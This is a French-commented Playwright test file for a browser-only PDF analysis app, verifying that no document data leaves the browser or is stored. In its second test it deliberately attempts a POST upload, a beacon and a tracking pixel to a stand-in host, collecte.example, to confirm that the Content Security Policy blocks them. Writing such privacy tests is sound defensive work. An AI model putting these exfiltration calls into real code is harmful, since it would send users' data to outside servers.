/**
 * Confidentialité : aucune donnée du document ne doit quitter le navigateur, ni être conservée.
 */
import { buildRichPdf } from '../src/test/pdf-fixtures';
import { pdfFile, openPage, selectPdf, test, startAnalysis, expect } from './helpers';

test.describe('confidentialité', () => {
  test('aucune donnée ne sort du navigateur pendant tout le parcours', async ({
    page,
    context,
    baseURL,
  }) => {
    const origin = new URL(baseURL ?? 'http://localhost:4173').origin;
    const requests: Array<{ url: string; method: string; body: boolean }> = [];
    const sockets: string[] = [];
    page.on('request', (request) =>
      requests.push({
        url: request.url(),
        method: request.method(),
        body: request.postDataBuffer() !== null,
      }),
    );
    page.on('websocket', (socket) => sockets.push(socket.url()));
    await page.addInitScript(() => {
      const store = window as unknown as { __beacons: string[] };
      store.__beacons = [];
      const original = navigator.sendBeacon.bind(navigator);
      navigator.sendBeacon = (url, data) => {
        store.__beacons.push(String(url));
        return original(url, data);
      };
    });

    const secretName = 'dossier-client-confidentiel-4821.pdf';
    await openPage(page, '/');
    await selectPdf(page, pdfFile(secretName, await buildRichPdf()));
    await startAnalysis(page);
    await page.waitForURL('**/rapport');
    for (const button of ['Télécharger mon rapport', 'Exporter en JSON']) {
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: button }).click(),
      ]);
      await download.path();
    }
    await page.getByRole('button', { name: 'Analyser un autre document' }).click();
    await page.waitForURL((url) => url.pathname === '/');

    // Le routeur Next.js précharge les liens visibles (GET et HEAD sans corps, même domaine) : seuls les
    // envois possibles (méthode à corps ou corps présent) sont interdits.
    const outside = requests.filter((request) => {
      const url = new URL(request.url);
      return url.origin !== origin && url.protocol !== 'blob:' && url.protocol !== 'data:';
    });
    expect(outside, 'aucune requête vers un autre domaine').toEqual([]);
    expect(
      requests.filter((request) => !['GET', 'HEAD'].includes(request.method) || request.body),
      'aucun envoi de données',
    ).toEqual([]);
    expect(
      requests.filter((request) => request.url.includes('dossier-client')),
      'nom du fichier absent des URL',
    ).toEqual([]);
    expect(sockets, 'aucune connexion WebSocket').toEqual([]);
    expect(
      await page.evaluate(() => (window as unknown as { __beacons: string[] }).__beacons),
    ).toEqual([]);
    expect(context.serviceWorkers(), 'aucun service worker').toEqual([]);
    expect(await context.cookies(), 'aucun cookie').toEqual([]);
    const stored = await page.evaluate(async () => ({
      localStorage: localStorage.length,
      sessionStorage: sessionStorage.length,
      indexedDB: (await indexedDB.databases()).length,
      caches: (await caches.keys()).length,
    }));
    expect(stored).toEqual({ localStorage: 0, sessionStorage: 0, indexedDB: 0, caches: 0 });
  });

  test('la politique de sécurité bloque toute connexion vers un autre domaine', async ({
    page,
    consoleGuard,
  }) => {
    // Les violations bloquées sont signalées dans la console : c'est le comportement attendu ici.
    consoleGuard.allow(/Content Security Policy/);
    await openPage(page, '/');
    const result = await page.evaluate(async () => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', (event) =>
        violations.push(`${event.effectiveDirective} ${event.blockedURI}`),
      );
      const upload = await fetch('https://collecte.example/upload', {
        method: 'POST',
        body: 'données',
      }).then(
        () => 'envoyé',
        () => 'bloqué',
      );
      navigator.sendBeacon('https://collecte.example/beacon', 'données');
      const image = new Image();
      image.src = 'https://collecte.example/pixel.gif';
      await new Promise((resolve) => setTimeout(resolve, 500));
      return { upload, violations };
    });
    expect(result.upload).toBe('bloqué');
    expect(result.violations).toEqual(
      expect.arrayContaining([
        'connect-src https://collecte.example/upload',
        'connect-src https://collecte.example/beacon',
        'img-src https://collecte.example/pixel.gif',
      ]),
    );
  });
});
